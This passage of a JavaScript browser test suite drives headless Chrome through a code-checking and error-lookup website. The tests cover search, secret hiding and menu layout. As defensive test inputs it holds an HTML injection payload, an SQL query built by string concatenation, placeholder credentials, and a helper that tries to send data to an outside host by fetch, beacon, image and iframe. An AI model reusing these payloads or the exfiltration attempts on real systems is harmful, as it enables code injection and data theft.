// Opens the website in a real Chrome, mostly the page check/. The important test here is the last one: people
// trust this page with their code, so nothing may get out. Run it from the main folder:
//   go run ./website && node --test website/browser.test.js
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { createServer } from "node:http";
import { createRequire } from "node:module";
import { tmpdir } from "node:os";
import { extname, join } from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";

const chrome = [process.env.CHROME, "/usr/bin/google-chrome", "/usr/bin/chromium", "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
  "C:/Program Files/Google/Chrome/Application/chrome.exe"].find((file) => file && existsSync(file));
const skip = !chrome && !process.env.CI ? "Chrome isn't installed here" : false; // in CI, it must run

const files = fileURLToPath(new URL("public", import.meta.url));
const TYPES = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css", ".json": "application/json", ".svg": "image/svg+xml" };

const listen = async (answer) => {
  const server = createServer(answer);
  await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
  return { server, address: `http://127.0.0.1:${server.address().port}` };
};

// withoutPolicy takes the rule of a page away, so that a test can add its own script to it.
const withoutPolicy = (page) => page.replace(/<meta http-equiv="Content-Security-Policy"[^>]*>/, "");

const silent = "the page said nothing for 40 seconds";

// visit opens a page in Chrome until the page sends something to /told, and returns that.
// change can edit a file before the browser gets it. On GitHub, Chrome sometimes doesn't
// start for a while, so a page that says nothing gets a second try in a new Chrome.
async function visit(path, change, options = []) {
  try {
    return await visitOnce(path, change, options);
  } catch (error) {
    if (error.message !== silent) throw error;
    return await visitOnce(path, change, options);
  }
}

async function visitOnce(path, change, options) {
  let tell;
  const told = new Promise((resolve) => { tell = resolve; });
  const { server, address } = await listen((request, response) => {
    const name = new URL(request.url, "http://x").pathname;
    if (name === "/told") {
      let body = "";
      request.on("data", (part) => { body += part; }).on("end", () => { response.end(); tell(JSON.parse(body)); });
      return;
    }
    const file = join(files, name.endsWith("/") ? `${name}index.html` : name);
    if (!existsSync(file)) return response.writeHead(404).end();
    const data = readFileSync(file);
    response.setHeader("Content-Type", TYPES[extname(file)] ?? "application/octet-stream");
    response.end(change(name, TYPES[extname(file)] ? data.toString() : data));
  });
  const profile = mkdtempSync(join(tmpdir(), "oopsdex-chrome-"));
  const browser = spawn(chrome, ["--headless", "--no-sandbox", "--disable-gpu", "--no-first-run", "--no-proxy-server", `--user-data-dir=${profile}`,
    "--host-resolver-rules=MAP * ~NOTFOUND, EXCLUDE 127.0.0.1", ...options, address + path], { stdio: "ignore" });
  const closed = new Promise((resolve) => { browser.on("close", resolve); });
  let timer;
  try {
    return await Promise.race([told, new Promise((_, reject) => { timer = setTimeout(() => reject(new Error(silent)), 40_000); })]);
  } finally {
    clearTimeout(timer);
    browser.kill();
    await closed;
    server.closeAllConnections();
    server.close();
    try {
      rmSync(profile, { recursive: true, force: true, maxRetries: 5 });
    } catch {} // a part of Chrome can still be closing. The system empties this folder later.
  }
}

// drive opens a page in Chrome like visit, but the test then uses it from outside, with real keys,
// clicks and sizes. It speaks the DevTools protocol: https://chromedevtools.github.io/devtools-protocol/.
async function drive(path, change, use) {
  const { server, address } = await listen((request, response) => {
    const name = new URL(request.url, "http://x").pathname;
    const file = join(files, name.endsWith("/") ? `${name}index.html` : name);
    if (!existsSync(file)) return response.writeHead(404).end();
    const data = readFileSync(file);
    response.setHeader("Content-Type", TYPES[extname(file)] ?? "application/octet-stream");
    response.end(change(name, TYPES[extname(file)] ? data.toString() : data));
  });
  const profile = mkdtempSync(join(tmpdir(), "oopsdex-chrome-"));
  const browser = spawn(chrome, ["--headless", "--no-sandbox", "--disable-gpu", "--no-first-run", "--no-proxy-server", `--user-data-dir=${profile}`,
    "--host-resolver-rules=MAP * ~NOTFOUND, EXCLUDE 127.0.0.1", "--remote-debugging-port=0", "about:blank"], { stdio: "ignore" });
  const closed = new Promise((resolve) => { browser.on("close", resolve); });
  // until waits until something is there, or fails.
  const until = async (look, what) => {
    for (const end = Date.now() + 30_000; Date.now() < end; await new Promise((done) => setTimeout(done, 50))) {
      const found = await look();
      if (found) return found;
    }
    throw new Error(`waited too long for ${what}`);
  };
  let socket;
  try {
    const port = await until(() => existsSync(join(profile, "DevToolsActivePort")) && readFileSync(join(profile, "DevToolsActivePort"), "utf8").match(/^\d+(?=\n)/)?.[0], "Chrome");
    const tab = await until(async () => (await (await fetch(`http://127.0.0.1:${port}/json`)).json()).find(({ type }) => type === "page"), "a tab");
    socket = new WebSocket(tab.webSocketDebuggerUrl);
    await new Promise((resolve, reject) => { socket.onopen = resolve; socket.onerror = reject; });
    const open = new Map();
    let last = 0;
    socket.onmessage = ({ data }) => {
      const { id, result, error } = JSON.parse(data);
      if (error) open.get(id)?.reject(new Error(error.message));
      else open.get(id)?.resolve(result);
      open.delete(id);
    };
    const ask = (method, params = {}) => new Promise((resolve, reject) => {
      open.set(++last, { resolve, reject });
      socket.send(JSON.stringify({ id: last, method, params }));
    });
    const run = async (expression) => {
      const { result, exceptionDetails } = await ask("Runtime.evaluate", { expression, awaitPromise: true, returnByValue: true });
      if (exceptionDetails) throw new Error(exceptionDetails.exception?.description ?? exceptionDetails.text);
      return result.value;
    };
    const keys = { Tab: 9, Enter: 13, Escape: 27 };
    const mouse = async (x, y) => {
      for (const type of ["mousePressed", "mouseReleased"]) await ask("Input.dispatchMouseEvent", { type, x, y, button: "left", clickCount: 1 });
    };
    await use({
      run,
      until: (expression) => until(() => run(expression).catch(() => false), expression),
      size: (width, height) => ask("Emulation.setDeviceMetricsOverride", { width, height, deviceScaleFactor: 1, mobile: width < 700 }),
      still: () => ask("Emulation.setEmulatedMedia", { features: [{ name: "prefers-reduced-motion", value: "reduce" }] }),
      computer: (look) => ask("Emulation.setEmulatedMedia", { features: [{ name: "prefers-color-scheme", value: look }] }),
      go: (to) => ask("Page.navigate", { url: address + to }),
      type: (text) => ask("Input.insertText", { text }),
      press: async (key, modifiers = 0) => {
        const event = { key, code: key, windowsVirtualKeyCode: keys[key], modifiers, ...(key === "Enter" && { text: "\r" }) };
        await ask("Input.dispatchKeyEvent", { type: "keyDown", ...event });
        await ask("Input.dispatchKeyEvent", { type: "keyUp", ...event });
      },
      clickAt: mouse,
      click: async (selector) => {
        const { result: page } = await ask("Runtime.evaluate", { expression: "document" });
        const { result, exceptionDetails } = await ask("Runtime.callFunctionOn", { objectId: page.objectId, arguments: [{ value: selector }], returnByValue: true, functionDeclaration: `function (selector) {
          const one = this.querySelector(selector), box = (one.scrollIntoView({ block: "center" }), one.getBoundingClientRect());
          return [box.left + box.width / 2, box.top + box.height / 2];
        }` });
        if (exceptionDetails) throw new Error(`can't click ${selector}: ${exceptionDetails.exception?.description}`);
        await mouse(...result.value);
      },
    }, path);
  } finally {
    socket?.close();
    browser.kill();
    await closed;
    server.closeAllConnections();
    server.close();
    try {
      rmSync(profile, { recursive: true, force: true, maxRetries: 5 });
    } catch {} // see visitOnce
  }
}

test("the search works in a browser that can't read every pattern", { skip }, async () => {
  const page = await visit("/", (name, data) => {
    if (name === "/search.json") {
      const handbook = JSON.parse(data);
      handbook.checks[0].match.push("(?new:x)"); // like (?i:x) in Safari before version 26
      return JSON.stringify(handbook);
    }
    return name !== "/page.js" ? data : `${data}
      lookUp("CSRF token mismatch.", false).then(({ words, sure }) =>
        fetch("/told", { method: "POST", body: JSON.stringify({ words, id: sure?.id }) }));`;
  });
  assert.deepEqual(page, { words: ["Found it:"], id: "errors/php/laravel/csrf-token-mismatch" });
});

test("the page checks the example", { skip }, async () => {
  const page = await visit("/check/?example", (name, data) => (name !== "/check/report.js" ? data : `${data}
    const look = setInterval(() => {
      if (!document.querySelector("#top.done")) return;
      clearInterval(look);
      for (const all of document.querySelectorAll("#report details")) all.open = true;
      const page = { say: say.textContent, report: report.innerText, html: document.documentElement.outerHTML };
      document.querySelector(".question button").click();
      setInterval(() => {
        if (!/Asking/.test(report.innerText)) fetch("/told", { method: "POST", body: JSON.stringify({ ...page, answer: report.innerText }) });
      }, 50);
    }, 50);`));
  assert.equal(page.say, "Found 4 possible problems in the example.");
  for (const want of ["An AWS access key is in the code", "resources/js/upload.js:3", "A secret Stripe key is in the code",
    "Laravel's debug mode is switched on in the code", "Ask OSV.dev and Packagist", "lodash 4.17.15"]) {
    assert.ok(page.report.includes(want), `the report has no "${want}":\n${page.report}`);
  }
  assert.ok(!/Asking|can't reach/i.test(page.report), "the page asked about the packages without a click");
  assert.match(page.answer, /Can't reach .*so the packages weren't checked/); // this Chrome has no internet
  for (const secret of ["0123456789ABCDEF", "0123456789abcd"]) assert.ok(!page.html.includes(secret), "a key is on the page");
});

test("the page share/ hides the secrets of the example", { skip }, async () => {
  const page = await visit("/share/?example", (name, data) => (name !== "/check/share.js" ? data : `${data}
    const look = setInterval(() => {
      if (document.getElementById("out").hidden || document.getElementById("fixes").hidden) return;
      clearInterval(look);
      fetch("/told", { method: "POST", body: JSON.stringify({ summary: summary.textContent, result: result.textContent,
        marks: result.querySelectorAll("mark").length, status: status.textContent, html: document.getElementById("out").outerHTML,
        fixes: document.getElementById("fixes").innerText, links: [...document.querySelectorAll("#fixes a")].map((a) => new URL(a.href).pathname) }) });
    }, 50);`));
  assert.equal(page.summary, "Hid 3 secrets, 1 email address, 1 public IP address and 1 user name in a path. " +
    "Read it before you share it: Oopsdex can miss secrets that it doesn't know.");
  for (const want of ["Login failed for [email-1] from [ip-1]", "postgresql://shop:[hidden]@10.0.0.5:5432/shop", "Authorization: Bearer [hidden]",
    "?token=[hidden]", "at /home/[user]/shop/", "Connection refused (Connection: mysql, Host: 10.0.0.5)"]) {
    assert.ok(page.result.includes(want), `the result has no "${want}":\n${page.result}`);
  }
  assert.equal(page.marks, 6);
  // Then it explains the errors of the clean log, with links to their pages.
  assert.match(page.fixes, /The error in this log, and how to fix it/);
  assert.match(page.fixes, /Laravel can't reach the database server/);
  assert.deepEqual(page.links, ["/errors/php/laravel/sqlstate-2002-connection-refused/"]);
  assert.equal(page.status, "Stays in your browser. Nothing is sent.");
  for (const secret of ["ana.lopez", "85.12.34.56", "Winter2024", "eyJhbGci", "8f2a9c1d", "analopez"]) {
    assert.ok(!page.html.includes(secret), `"${secret}" is still on the page`);
  }
});

test("the scripts speak the language of the page", { skip }, async () => {
  const check = await visit("/ku/check/?example", (name, data) => (name !== "/check/report.js" ? data : `${data}
    const look = setInterval(() => {
      if (!hero.classList.contains("done")) return;
      clearInterval(look);
      fetch("/told", { method: "POST", body: JSON.stringify({ say: say.textContent, report: report.lang, link: report.querySelector(".text a").href }) });
    }, 50);`));
  assert.equal(check.say, "Di nimûne de 4 pirsgirêkên gengaz hatin dîtin.");
  assert.equal(check.report, "en"); // it comes from the handbook
  assert.match(new URL(check.link).pathname, /^\/security\//);

  const search = await visit("/ku/", (name, data) => (name !== "/page.js" ? data : `${data}
    const ask = async (value) => {
      text.value = value;
      const { words, entries } = await lookUp(value, false);
      const box = node("p", {}, ...words);
      return { words: box.textContent, link: box.querySelector("a")?.textContent, first: results(entries)[0]?.firstChild.getAttribute("href") };
    };
    const text = document.getElementById("text");
    fetch("/told", { method: "POST", body: JSON.stringify([await ask("npm error code ERESOLVE"), await ask("Zorblax quux failed: 0x1234 flim")]) });`));
  assert.equal(search[0].words, "Hat dîtin:");
  assert.match(new URL(search[0].first).pathname, /^\/errors\/js\/npm\/eresolve\//);
  assert.match(search[1].words, /^Oopsdex hîn vê çewtiyê nas nake\..* ji me re bibêje çawa, da ku/);
  assert.equal(search[1].link, "ji me re bibêje çawa");
});

// A long log goes into the Go program. A short text doesn't, and the page searches in it as always.
test("the start page finds the first error in a long log", { skip }, async () => {
  const filler = "all is well\n".repeat(50);
  const known = `${filler}npm error code E404\nnpm error 404 Not Found - GET https://registry.npmjs.org/raect - Not found\n`;
  const unknown = `DB_PASSWORD=Winter-2024\n${filler}zorblax: error: can't flim with Winter-2024 <img src=x onerror=alert(1)>\nmake: *** [all] Error 1\n`;
  const asked = [];
  const pages = await visit("/", (name, data) => {
    asked.push(name);
    return name !== "/page.js" ? data : `${data}
    const box = document.getElementById("text"), result = document.getElementById("result");
    const after = async (act) => {
      result.querySelector("p").textContent = "";
      act();
      for (let said = ""; !said || said.endsWith("…");) {
        await new Promise((done) => setTimeout(done, 50));
        said = result.querySelector("p").textContent;
      }
      return { say: result.querySelector("p").textContent, main: result.querySelector(".main")?.textContent, lines: result.querySelectorAll(".lines span").length,
        then: result.querySelector(".then").textContent, links: [...result.querySelectorAll("ul a")].map((a) => new URL(a.href).pathname), html: result.innerHTML,
        box: box.value.length };
    };
    const type = (value) => after(() => { box.value = value; box.dispatchEvent(new Event("input")); });
    (async () => {
      const short = await type("npm error code ERESOLVE");
      const known = await type(${JSON.stringify(known)});
      const unknown = await type(${JSON.stringify(unknown)});
      const healthy = await type(${JSON.stringify(filler)});
      const again = await type("npm error code ERESOLVE");
      box.value = "";
      const huge = await after(() => {
        const clipboardData = new DataTransfer();
        clipboardData.setData("text/plain", ${JSON.stringify(filler)}.repeat(200) + ${JSON.stringify(known)});
        box.dispatchEvent(new ClipboardEvent("paste", { clipboardData, bubbles: true, cancelable: true }));
      });
      fetch("/told", { method: "POST", body: JSON.stringify({ short, known, unknown, healthy, again, huge }) });
    })();`;
  });
  const NPM = ["/errors/js/npm/package-not-found/"];
  assert.equal(pages.short.say, "Found it:");
  assert.equal(pages.short.lines, 0);
  assert.deepEqual(pages.again, pages.short);

  assert.equal(pages.known.say, "The problem began in line 52 of 52.");
  assert.match(pages.known.main, /^52npm error 404 Not Found/);
  assert.deepEqual(pages.known.links, NPM);

  assert.equal(pages.unknown.say, "The problem began in line 52 of 53.");
  assert.equal(pages.unknown.main, "52zorblax: error: can't flim with [hidden] <img src=x onerror=alert(1)>");
  assert.match(pages.unknown.then, /^Oopsdex doesn't know this error yet, but it is the first one in this log\./);
  assert.ok(!/<img|Winter-2024/.test(pages.unknown.html), pages.unknown.html);

  assert.equal(pages.healthy.say, "Read 50 lines. No error in them stopped anything.");
  assert.equal(pages.healthy.lines, 0);

  // A browser needs seconds to put such a log into the box.
  assert.equal(pages.huge.say, "The problem began in line 10,052 of 10,052.");
  assert.deepEqual(pages.huge.links, NPM);
  assert.equal(pages.huge.box, 0);
  assert.deepEqual(asked.filter((name) => name.endsWith(".gz")), ["/check/program.wasm.gz"], "it loads the program only once");
});

// People also drop code on the page that asks whether it is safe. "No error" must not sound like an answer to that.
test("the start page leads from a dropped file without an error to the check", { skip }, async () => {
  const code = 'const rows = await db.query("SELECT * FROM orders WHERE user_id=" + req.query.user);\n';
  const dropped = {
    "orders.js": code, ".env": "DB_PASSWORD=Winter-2024\n", "long.js": "app.use(express.json());\n".repeat(60) + code,
    "shop.zip": "PK\u0003\u0004" + "\u0000\u0001\u0002\u0003".repeat(100), shop: "", "npm.log": "npm error code ERESOLVE\n",
  };
  const seen = await visit("/ku/", (name, data) => (name !== "/page.js" ? data : `${data}
    const say = document.querySelector("#result p"), then = document.querySelector(".then"), box = document.getElementById("search");
    const drag = (type, dataTransfer) => document.querySelector("h1").dispatchEvent(new DragEvent(type, { dataTransfer, bubbles: true, cancelable: true }));
    const seen = {};
    for (const [name, text] of Object.entries(${JSON.stringify(dropped)})) {
      const files = new DataTransfer();
      files.items.add(new File([text], name));
      say.textContent = "";
      scrollTo(0, 0);
      drag("dragenter", files);
      const { top, bottom } = box.getBoundingClientRect();
      drag("drop", files);
      while (!say.textContent || say.textContent.endsWith("…")) await new Promise((done) => setTimeout(done, 50));
      seen[name] = { then: then.textContent, link: then.querySelector("a") && new URL(then.querySelector("a").href).pathname, inSight: top >= 0 && bottom < innerHeight + 1 }; // browsers round where they scroll to
    }
    fetch("/told", { method: "POST", body: JSON.stringify(seen) });`));
  const { "npm.log": log, ...others } = seen;
  assert.deepEqual(log, { then: "", link: null, inSight: true });
  assert.equal(Object.keys(others).length, 5);
  for (const [name, { then, link, inSight }] of Object.entries(others)) {
    assert.match(then, /^Ev qutî tenê çewtiyan rave dike\./, name);
    assert.equal(link, "/ku/check/", name);
    assert.equal(inSight, true, `${name}: the box is out of sight while the file is over the page`);
  }
});

test("a link to the box for errors puts the cursor into it", { skip }, async () => {
  const tell = `const tell = () => fetch("/told", { method: "POST", body: JSON.stringify({ active: document.activeElement.id, box: scrollY > 0,
    heading: document.querySelector("#error h2").getBoundingClientRect().top >= 0 }) });`;
  const right = { active: "text", box: true, heading: true };
  // The second click must work like the first one.
  assert.deepEqual(await visit("/", (name, data) => (name !== "/page.js" ? data : `${data}\n${tell}
    addEventListener("load", async () => {
      for (const _ of [1, 2]) {
        document.activeElement.blur();
        scrollTo(0, 0);
        document.querySelector('.home a[href="#error"]').click();
        await new Promise((done) => setTimeout(done, 200));
      }
      tell();
    });`), ["--window-size=1366,768"]), right);
  // From another page, like the one for wrong addresses
  assert.deepEqual(await visit("/#error", (name, data) => (name !== "/page.js" ? data : `${data}\n${tell} addEventListener("load", () => setTimeout(tell, 500));`)), right);
});

test("a page that can't load its scripts says it", { skip }, async () => {
  const { say } = await visit("/check/?example", (name, data) => {
    if (name === "/check/run.js") return "this is not JavaScript";
    if (name !== "/check/report.js") return data;
    return `${data}\nsetInterval(() => { if (/stopped/.test(say.textContent)) fetch("/told", { method: "POST", body: JSON.stringify({ say: say.textContent }) }); }, 50);`;
  });
  assert.equal(say, "The check stopped. Load this page again, or try another browser.");
});

// Each of these tries to reach another website. The names say from where.
const escape = (from, other) => `
  const tries = {
    fetch: () => fetch("${other}/${from}-fetch", { mode: "no-cors" }),
    post: () => fetch("${other}/${from}-post", { method: "POST", mode: "no-cors", body: "code" }),
    import: () => import("${other}/${from}-import.js"),
    ${from === "page" ? `
    image: () => new Promise((done) => { const i = new Image(); i.onload = i.onerror = done; i.src = "${other}/page-image"; }),
    beacon: () => navigator.sendBeacon("${other}/page-beacon", "code"),
    frame: () => { const f = document.createElement("iframe"); f.src = "${other}/page-frame"; document.body.append(f); },` : ""}
  };
  await Promise.all(Object.values(tries).map(async (go) => { try { await go(); } catch {} }));
  await new Promise((done) => setTimeout(done, 300));`;

test("a list shows one framework, one language, or what somebody searches", { skip }, async () => {
  const seen = await visit("/errors/#php/laravel", (name, data) => (name !== "/page.js" ? data : `${data}
    (async () => {
      const seen = {};
      const look = (name) => {
        const parts = [...document.querySelectorAll(".part")].filter((part) => part.offsetParent);
        seen[name] = { parts: parts.map((part) => part.querySelector("h2").firstChild.nextSibling.textContent.trim()),
          choices: document.querySelector(".choices").offsetParent !== null,
          current: document.querySelector(".parts [aria-current]")?.hash };
      };
      const wait = () => new Promise((done) => setTimeout(done, 300));
      const go = async (hash) => { location.hash = hash; await wait(); };
      const search = (text) => { find.value = text; find.dispatchEvent(new Event("input")); };
      await wait();
      look("framework");
      search("laravel csrf");
      look("search");
      search("");
      await go("#php");
      look("language");
      await go("");
      look("start");
      fetch("/told", { method: "POST", body: JSON.stringify(seen) });
    })();`));
  assert.deepEqual(seen.framework, { parts: ["Laravel"], choices: false, current: "#php/laravel" });
  assert.deepEqual(seen.search.parts, ["Laravel"]);
  assert.equal(seen.search.choices, false);
  assert.deepEqual(seen.language.parts.slice(0, 2), ["PHP", "Laravel"]);
  assert.equal(seen.language.current, "#php");
  assert.deepEqual(seen.start, { parts: [], choices: true });
});

test("the search at the top finds every page, in the language of the page", { skip }, async () => {
  for (const [page, asked] of [
    ["/privacy/", { donate: "/donate/", "buy a tea": "/donate/", crypto: "/donate/", install: "/install/", download: "/install/", news: "/news/", support: "/support/", "get help": "/help/", priv: "/privacy/", contribute: "/contribute/", guides: "/guides/", share: "/share/", Check: "/check/", malware: "/malware/", security: "/security/", errors: "/errors/" }],
    ["/ckb/install/", { donate: "/ckb/donate/", question: "/help/", "چایەک بکڕە": "/ckb/donate/", "هەواڵ": "/news/", install: "/ckb/install/", guides: "/guides/" }],
    ["/tr/", { "çay": "/tr/donate/", cay: "/tr/donate/" }],
  ]) {
    const seen = await visit(page, (name, data) => (name !== "/page.js" ? data : `${data}
      (async () => {
        const seen = {};
        for (const words of ${JSON.stringify(Object.keys(asked))}) {
          const { entries, words: says } = await lookUp(words, true);
          seen[words] = [entries[0]?.url?.replace(location.origin, ""), says.length];
        }
        seen.error = (await lookUp("CSRF token mismatch.", true)).sure?.id;
        seen.nothing = (await lookUp("qqqqq", true)).words[0];
        await fetch("/told", { method: "POST", body: JSON.stringify(seen) });
      })();`));
    for (const [words, want] of Object.entries(asked)) assert.deepEqual(seen[words], [want, 1], `${page}: ${words}`);
    assert.equal(seen.error, "errors/php/laravel/csrf-token-mismatch", "an error is still the first thing");
    if (page === "/privacy/") assert.match(seen.nothing, /^Nothing found/);
  }
});

test("the search at the top finds malware and guides, and the page of a kind has its own search", { skip }, async () => {
  const seen = await visit("/malware/remote/", (name, data) => (name !== "/page.js" ? data : `${data}
    (async () => {
      const wait = () => new Promise((done) => setTimeout(done, 50));
      const text = document.getElementById("quick"), hits = document.querySelector(".quick .hits");
      const ask = async (words) => {
        text.value = words;
        hits.querySelector("ul").replaceChildren();
        text.dispatchEvent(new Event("input"));
        while (!hits.querySelector("a")) await wait();
        return [...hits.querySelectorAll("a")].map((a) => a.getAttribute("href").replace(location.origin, ""));
      };
      const seen = { family: await ask("asyncrat"), line: await ask("dtrack"), microsoft: await ask("Backdoor:MSIL/AsyncRAT"), shared: await ask("Trojan:Win32/Wacatac.B!ml"), guide: await ask("firewall windows"), error: await ask("sql injection") };
      const list = () => [...document.querySelectorAll(".families li")].filter((li) => li.offsetParent).length;
      seen.all = list();
      find.value = "webcam";
      find.dispatchEvent(new Event("input"));
      seen.found = list();
      seen.says = found.textContent;
      find.value = "nobody knows this";
      find.dispatchEvent(new Event("input"));
      seen.nothing = found.textContent;
      await fetch("/told", { method: "POST", body: JSON.stringify(seen) });
    })();`));
  assert.equal(seen.family[0], "/malware/remote/asyncrat/");
  assert.equal(seen.line[0], "/malware/stealer/#dtrack", "a family without its own page is a line on the page of its kind");
  assert.equal(seen.microsoft[0], "/malware/remote/asyncrat/");
  assert.equal(seen.shared[0], "/malware/wacatac/", "a name that many things share has a page too");
  assert.ok(seen.guide.includes("/guides/windows/firewall/"), seen.guide);
  assert.match(seen.error[0], /^\/security\//, "errors and security checks come before malware");
  assert.ok(seen.all > 300 && seen.found > 3 && seen.found < 50, `${seen.found} of ${seen.all}`);
  assert.equal(seen.says, `${seen.found} found`);
  assert.match(seen.nothing, /^Nothing found/);
});

test("the tasks have filters and pages", { skip }, async () => {
  // The website of a test has no tasks from GitHub, so this one gets its own: 45 easy errors and 3 hard ones.
  const row = (n) => `<li data-level="${n > 45 ? "hard" : "easy"}" data-kind="${n > 45 ? "code" : "error"}"><a href="#t${n}">Task ${n}</a></li>`;
  const list = `<ul class="board-list" data-one="1 open task" data-many="{1} open tasks">${Array.from({ length: 48 }, (_, i) => row(i + 1)).join("")}</ul>`;
  const page = readFileSync(join(fileURLToPath(new URL("pages", import.meta.url)), "contribute.html"), "utf8");
  const filters = page.slice(page.indexOf('<div class="filters"'), page.indexOf("{{end}}<div class=\"tasks\">"));
  const steps = await visit("/contribute/?page=2", (name, data) => name !== "/contribute/index.html" && name !== "/contribute/" ? data : withoutPolicy(data)
    .replace("</main>", `${filters.replace("<div class=\"filter\"", "<input name=\"word\">$&")}<div class="board"><p id="shown"></p><p id="taken">2 more</p>${list}<p class="empty" hidden></p><nav class="pages" hidden></nav></div></main>`)
    .replace("</body>", `<script type="module">
      const wait = () => new Promise((resolve) => setTimeout(resolve, 150));
      const say = () => ({ shown: document.getElementById("shown").textContent, address: location.search, taken: !document.getElementById("taken").hidden,
        tasks: [...document.querySelectorAll(".board-list li:not([hidden])")].map((li) => li.textContent.slice(5)),
        pages: [...document.querySelectorAll(".pages:not([hidden]) > *")].map((el) => el.textContent + (el.ariaCurrent ? "*" : "")).join(" ") });
      const steps = [];
      while (!document.querySelector(".pages a")) await wait();
      steps.push(say());
      document.querySelector('.pages [rel="next"]').click(); await wait(); steps.push({ ...say(), focus: document.activeElement.textContent });
      history.back(); await wait(); await wait(); steps.push(say());
      document.querySelector('[data-level="hard"]').click(); await wait(); steps.push(say());
      const word = document.querySelector('[name="word"]');
      word.value = "TASK 47"; word.dispatchEvent(new Event("input", { bubbles: true })); await wait(); steps.push(say());
      const hidden = document.querySelector('[data-kind="check"]').hidden;
      await fetch("/told", { method: "POST", body: JSON.stringify({ steps, hidden }) });
    </script></body>`));
  const [second, third, back, hard, found] = steps.steps;
  assert.equal(second.shown, "48 open tasks, 21 to 40 here");
  assert.deepEqual([second.tasks.length, second.tasks[0], second.pages], [20, "21", "Back 1 2* 3 Next"]);
  assert.deepEqual([third.address, third.tasks[0], third.tasks.length, third.pages, third.focus], ["?page=3", "41", 8, "Back 1 2 3*", "Task 41"]);
  assert.deepEqual([back.address, back.tasks[0]], ["?page=2", "21"]);
  assert.deepEqual([hard.address, hard.shown, hard.tasks, hard.pages], ["?level=hard", "3 open tasks fit these filters", ["46", "47", "48"], ""]);
  assert.deepEqual([found.address, found.shown, found.tasks], ["?level=hard&word=TASK+47", "1 open task fits these filters", ["47"]]);
  assert.deepEqual([second, back, hard].map((step) => step.taken), [true, true, false], "the number of taken tasks is for all tasks, so not with a filter");
  assert.equal(steps.hidden, true, "a filter that no task fits isn't shown");
});

test("the menu is one line on a computer and behind a button on a phone, and no page is wider than its window", { skip }, async () => {
  // Each width is a frame, because the window of the test has one size.
  const seen = await visit("/privacy/", (name, data) => (name !== "/privacy/index.html" && name !== "/privacy/" ? data : withoutPolicy(data).replace("</body>", `<script type="module">
    // "More" on a computer: a click opens it, and Escape closes it.
    function more(inside, links, width) {
      const list = inside.querySelector(".others"), summary = list.querySelector("summary"), download = inside.querySelector(".download");
      if (!list.offsetParent) return { download: download.offsetParent !== null };
      const middle = (el) => { const box = el.getBoundingClientRect(); return box.top + box.height / 2; };
      const straight = Math.abs(middle(summary) - middle(links[0])) < 2 && Math.abs(middle(download) - middle(inside.querySelector(".brand"))) < 5;
      summary.click();
      const box = list.querySelector("ul").getBoundingClientRect();
      const inSight = list.open && box.left >= 0 && box.right <= width;
      const shown = [...list.querySelectorAll("li a")].filter((a) => a.offsetParent).length;
      summary.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true }));
      return { download: download.offsetParent !== null, straight, inSight, inMore: shown, closes: !list.open };
    }
    if (self === top) {
      const seen = {};
      for (const page of ["/", "/check/", "/errors/", "/install/", "/contribute/", "/privacy/", "/malware/stealer/", "/malware/remote/asyncrat/", "/malware/wacatac/", "/malware/stealer/lumma-stealer/", "/guides/", "/guides/macos/scanner/", "/ku/", "/ku/install/", "/ckb/", "/ar/", "/ar/check/", "/ar/errors/", "/tr/", "/pt-br/"]) for (const width of [320, 390, 768, 860, 861, 1024, 1239, 1240, 1280, 1366, 1440, 1920, 2560]) {
        const frame = document.createElement("iframe");
        frame.style = "width:" + width + "px;height:800px;border:0";
        frame.src = page;
        await new Promise((resolve) => { frame.onload = resolve; document.body.append(frame); });
        const inside = frame.contentDocument;
        await frame.contentWindow.document.fonts.ready;
        const top = (el) => Math.round(el.getBoundingClientRect().top);
        const links = [...inside.querySelectorAll("header nav > a")].filter((a) => a.offsetParent);
        const nav = inside.querySelector("header nav");
        const button = inside.querySelector(".menu");
        const closed = links.length;
        const places = [".brand img", ".menu", "header nav > a", ".quick", ".languages", "header .wide > .look", ".treats", ".download"].map((name) => { const box = inside.querySelector(name).getBoundingClientRect(); return name + " " + Math.round(box.left) + " " + Math.round(box.width); });
        // Everything in the row, from its start to its end. Nothing may lie on something else, and the words of the red button must fit.
        const row = [...inside.querySelectorAll("header .wide > *")].filter((el) => el.offsetParent && (width >= 1240 || el !== nav)).map((el) => el.getBoundingClientRect()).sort((a, b) => a.left - b.left);
        const apart = row.every((box, i) => box.left >= 0 && box.right <= width && (i === 0 || box.left >= row[i - 1].right - 1));
        const [red, words, glass] = [".treats", ".treats span", ".treats svg"].map((name) => inside.querySelector(name).getBoundingClientRect());
        const fits = words.left >= red.left && words.right <= red.right && (glass.top < red.bottom || width < 480);
        if (button.offsetParent) button.click();
        const large = (all) => [...nav.querySelectorAll(all)].filter((a) => a.checkVisibility() && a.getBoundingClientRect().left >= 0 && a.getBoundingClientRect().right <= width && a.offsetHeight >= 44 && a.offsetHeight < 62).length;
        const opened = large(":scope > a");
        // On a phone, the language and the look are in the row at the top while the menu is open, without lying on something else.
        const top2 = [".brand", "nav .languages", "nav .look", ".menu"].map((name) => inside.querySelector(name).getBoundingClientRect()).sort((a, b) => a.left - b.left);
        const swapped = top2.every((box, i) => box.bottom <= 66 && box.right <= width && (i === 0 || box.left >= top2[i - 1].right - 1)) && !inside.querySelector(".treats").checkVisibility({ visibilityProperty: true });
        nav.querySelector(".languages summary").click();
        const languages = large(".languages a");
        seen[page + " " + width] = { places, button: button.offsetParent !== null, closed, opened, apart, fits, look: [...inside.querySelectorAll(".look")].filter((el) => el.checkVisibility()).length, swapped, all: nav.querySelectorAll(":scope > a").length, languages, ...more(inside, links, width), high: inside.querySelector("header").offsetHeight, wide: inside.documentElement.scrollWidth > width, lines: new Set(links.map(top)).size,
          broken: links.some((a) => a.offsetHeight > 50), beside: top(nav) < inside.querySelector(".brand").getBoundingClientRect().bottom - 5 };
        frame.remove();
      }
      await fetch("/told", { method: "POST", body: JSON.stringify(seen) });
    }
  </script></body>`)));
  for (const [where, { places, wide, lines, broken, beside, button, closed, opened, all, languages, high, download, straight, inSight, inMore, closes, apart, fits, look, swapped }] of Object.entries(seen)) {
    const width = Number(where.split(" ")[1]);
    const start = where.replace(/^\/((?:ku|ckb|ar|tr|pt-br)\/)?.* /, "/$1 ");
